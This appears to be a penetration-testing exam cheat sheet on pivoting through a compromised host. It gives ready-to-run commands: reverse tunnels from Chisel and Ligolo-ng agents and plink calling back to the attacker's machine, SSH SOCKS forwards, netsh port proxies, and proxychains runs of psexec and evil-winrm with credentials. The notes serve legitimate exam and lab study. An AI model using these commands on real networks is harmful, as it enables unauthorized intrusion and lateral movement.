# Tunneling, port forwarding & pivoting

[← Back to index](../README.md)

> When a compromised host can reach an internal subnet you can't, tunnel through it. **The exam may require pivoting** (commonly into the AD set). Re-run enumeration against internal hosts once the tunnel is up.

## Spot the need

```bash
# on the pivot host: find a second NIC / internal subnet
ip a ; ip route ; arp -a                 # Linux
ipconfig /all ; route print ; arp -a     # Windows
# find live internal hosts from the pivot
for i in $(seq 1 254); do ping -c1 -W1 10.10.20.$i >/dev/null && echo 10.10.20.$i up; done
```

## SSH (when you have SSH creds on the pivot)

```bash
# local forward: reach ONE internal port via your localhost
ssh -L 8080:10.10.20.5:80 user@$PIVOT        # kali:8080 -> internal:80
# dynamic (SOCKS) proxy: reach the WHOLE subnet via proxychains
ssh -D 1080 user@$PIVOT                        # then set socks5 127.0.0.1 1080 in /etc/proxychains4.conf
proxychains nmap -sT -Pn -p445,3389 10.10.20.5
# remote forward: bring an internal port back to Kali (pivot can reach you)
ssh -R 1080 user@$PIVOT                         # reverse SOCKS
```

## Chisel (no SSH — upload a static binary)

```bash
# Kali (server, reverse SOCKS)
./chisel server -p 8000 --reverse
# on the pivot (client) -> gives Kali a SOCKS proxy on 1080 into the pivot's networks
./chisel client $LHOST:8000 R:socks
# then: proxychains <tool> <internal_ip>
# single port instead of SOCKS:
./chisel client $LHOST:8000 R:3389:10.10.20.5:3389     # kali:3389 -> internal RDP
```

## Ligolo-ng (cleanest for full subnet access)

```bash
# Kali: create the tun interface + listener
sudo ip tuntap add user $(whoami) mode tun ligolo; sudo ip link set ligolo up
./proxy -selfcert -laddr 0.0.0.0:11601
# on the pivot (agent):
./agent -connect $LHOST:11601 -ignore-cert
# in the proxy console: session -> pick agent -> start_tunnel
# Kali: route the internal subnet through ligolo (no proxychains needed!)
sudo ip route add 10.10.20.0/24 dev ligolo
# now tools hit 10.10.20.x natively
```

## proxychains usage

```bash
# /etc/proxychains4.conf  ->  socks5 127.0.0.1 1080   (use quiet mode: set 'quiet_mode')
proxychains nmap -sT -Pn -p- 10.10.20.5
proxychains netexec smb 10.10.20.5 -u $USER -p $PASS
proxychains evil-winrm -i 10.10.20.5 -u $USER -p $PASS
proxychains impacket-psexec $DOMAIN/$USER:$PASS@10.10.20.5
```

## Windows pivot port forward (plink / netsh)

```powershell
# netsh portproxy (admin) — expose internal port on the pivot
netsh interface portproxy add v4tov4 listenport=3389 listenaddress=0.0.0.0 connectport=3389 connectaddress=10.10.20.5
# plink reverse SSH back to Kali
plink.exe -R 1080 -N -ssh user@$LHOST
```

## Decision flow

```mermaid
flowchart TD
  A["compromised pivot host"] --> B["find internal subnet (ip/route/arp)"]
  B --> C{"have SSH creds on pivot?"}
  C -->|yes| D["ssh -D SOCKS / -L port"]
  C -->|no| E["upload chisel or ligolo agent"]
  D --> F["proxychains / native route -> internal hosts"]
  E --> F
  F --> G["re-run nmap + enum on internal targets (-sT -Pn)"]
  G --> H["foothold internal host -> repeat"]
```

## Gotchas

- Through a SOCKS proxy use **TCP connect** scans only: `nmap -sT -Pn` (no `-sS`, no UDP, no ping).
- ICMP won't traverse SOCKS — don't rely on ping to check "up"; try a TCP port instead.
- Ligolo's native routing avoids proxychains quirks (DNS, UDP) — prefer it when you can run the agent.
- Keep tunnels alive: run the agent/listener in the background and monitor; losing the pivot drops all internal access.
